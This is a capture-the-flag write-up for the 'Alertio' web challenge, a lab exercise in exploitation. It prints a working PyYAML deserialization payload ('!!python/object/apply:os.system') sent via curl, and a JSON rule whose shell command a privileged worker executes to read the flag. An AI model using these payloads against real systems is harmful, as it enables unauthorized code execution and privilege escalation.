---
title: "Alertio"
summary: "An unsafe YAML policy import (yaml.load) gives RCE as the web user; the flag is only readable by a worker that runs the command field of any rule dropped in a group-writable directory."
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters). Individual write-up, played under the handle **r0r0**. Flags are redacted on purpose (`WEBVERSE{REDACTED}`).*

## Briefing

> Alertio is a monitoring/alerting console. You define rules on its metrics, get notified when a threshold is crossed, and the whole **alerting policy** is managed in one place. Policy import/export is done in **YAML**.

A YAML configuration import parsed on the server side: a lead towards **insecure deserialization**.

## Recon

- Routes: `/rules`, `/rules/new`, `/rules/import`, `/monitors/*`, `/help`.
- `/help`: "Rules round-trip as **YAML**". `POST /rules/import` takes a `rules` field (YAML) + `monitor`.
- **Fingerprint**: invalid YAML returns `Could not parse policy: ParserError`, a **PyYAML** exception, so the backend is **Python**. Headers: `gunicorn/22.0.0`, Python 3.11.

## Exploitation

### 1. Insecure YAML deserialization (RCE as `web`)

The import calls an **unsafe** `yaml.load` (no `SafeLoader`): arbitrary Python objects can be instantiated through `!!python/object/apply` tags.

Time-based confirmation:

```bash
curl -b jar -X POST "$U/rules/import" \
  --data-urlencode 'monitor=seed-cpu' \
  --data-urlencode 'rules=!!python/object/apply:os.system ["sleep 6"]'
# ~8 s of latency = execution confirmed
```

We get a shell **as `web`** (exfiltration through the served `/static/` folder, base64-encoded payload to avoid escaping issues):

```
uid=1101(web) gid=1101(web) groups=1101(web),999(alertio)   CWD=/opt/alertio
```

### 2. Escalation through the worker (`web` to `worker`)

The flag is **not readable by `web`**. The architecture (supervisor) splits two processes: `web` (gunicorn, the YAML import) and `worker` (user `worker`, uid 1102, running a `worker.py` loop).

Reading `worker.py` through the `web` RCE:

```python
RULES_DIR = "/opt/alertio/rules.d"
...
command = rule.get("command", "")
if command:
    r = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=5)
    output = (r.stdout + r.stderr).strip()[:4000]
alerts[name] = {"state": "firing", "value": value, "output": output}
# written to /opt/alertio/results/results.json
```

For **every rule that fires**, the worker runs its **`command`** field in a shell **as `worker`**, and stores the output in `results.json`. The `rules.d/` folder is **group-writable (`alertio`)**, and `web` belongs to that group.

Through the `web` RCE we drop a rule that fires (readings are `cpu=42`, so `cpu > 0` triggers) with a `command` that reads the flag:

```json
{"name":"zzpwn","metric":"cpu","op":">","threshold":0,"enabled":true,
 "command":"id; grep -rao 'WEBVERSE{[^}]*}' /opt /srv /var /root /etc 2>/dev/null"}
```

After one cycle (~5 s), we read `results/results.json` back:

```json
"zzpwn":{"state":"firing","value":42,
 "output":"uid=1102(worker) gid=1102(worker) groups=1102(worker),999(alertio)\nWEBVERSE{REDACTED}\n..."}
```

## Recap

**Chain:** YAML policy import with unsafe `yaml.load` → **RCE** (user `web`) via `!!python/object/apply:os.system` → the flag is only readable by `worker`, which runs the `command` field of any rule in `rules.d/` (group-writable) → drop a firing rule whose `command` greps the flag → the worker executes it → flag in `results.json`.
